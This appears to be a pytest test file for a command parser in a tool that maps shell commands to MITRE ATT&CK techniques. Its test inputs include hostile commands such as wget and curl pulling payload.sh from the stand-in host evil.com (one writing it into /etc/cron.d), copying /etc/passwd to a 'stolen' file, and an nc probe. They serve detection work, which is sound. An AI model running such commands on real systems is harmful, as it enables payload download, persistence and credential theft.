"""
Tests for the Command Parser module.
"""

import pytest
from mitre_auto_mapper.parser import CommandParser, ParsedCommand


class TestCommandParser:
    """Test cases for CommandParser."""

    @pytest.fixture
    def parser(self):
        return CommandParser()

    def test_parse_simple_wget(self, parser):
        """Test parsing a simple wget command."""
        result = parser.parse("wget http://evil.com/payload.sh")

        assert result.command_name == "wget"
        assert len(result.urls) == 1
        assert "http://evil.com/payload.sh" in result.urls
        assert result.features["has_url"] is True

    def test_parse_curl_with_flags(self, parser):
        """Test parsing curl with flags."""
        result = parser.parse("curl -o /tmp/payload.sh http://evil.com/payload.sh")

        assert result.command_name == "curl"
        assert "-o" in result.flags
        assert len(result.file_paths) >= 1
        assert "/tmp/payload.sh" in result.file_paths

    def test_context_aware_parsing(self, parser):
        """Test that context affects feature extraction (I3TM extension)."""
        command = "wget http://evil.com/payload.sh -O /etc/cron.d/update"

        # Context 1: Web directory
        result_web = parser.parse(command, {"cwd": "/var/www/html", "user": "www-data"})
        assert result_web.features["is_web_dir"] is True
        assert result_web.features["is_cron_dir"] is False

        # Context 2: Cron directory
        result_cron = parser.parse(command, {"cwd": "/etc/cron.d", "user": "root"})
        assert result_cron.features["is_cron_dir"] is True
        assert result_cron.features["is_root"] is True

    def test_extract_ips(self, parser):
        """Test IP address extraction."""
        result = parser.parse("nc -zv 192.168.1.100 502")
        assert "192.168.1.100" in result.ip_addresses

    def test_extract_multiple_paths(self, parser):
        """Test multiple path extraction."""
        result = parser.parse("cp /etc/passwd /tmp/stolen.txt")
        assert "/etc/passwd" in result.file_paths
        assert "/tmp/stolen.txt" in result.file_paths

    def test_pipeline_splitting(self, parser):
        """Test command pipeline parsing."""
        result = parser.parse("cat /etc/passwd | grep root | wc -l")
        assert result.features["pipeline_length"] == 3
        assert "cat" in result.features["commands_in_pipeline"]
        assert "grep" in result.features["commands_in_pipeline"]

    def test_iot_keyword_detection(self, parser):
        """Test IoT/ICS keyword detection."""
        result = parser.parse("modbus-read -u 192.168.1.50 -p 502 -a 1")
        iot_kw = result.features["iot_keywords"]
        assert iot_kw["modbus"] > 0

    def test_quoted_arguments(self, parser):
        """Test parsing quoted arguments."""
        result = parser.parse('echo "hello world" > /tmp/output.txt')
        assert "hello world" in result.arguments

    def test_empty_command(self, parser):
        """Test parsing empty command."""
        result = parser.parse("")
        assert result.command_name == ""
        assert result.arguments == []
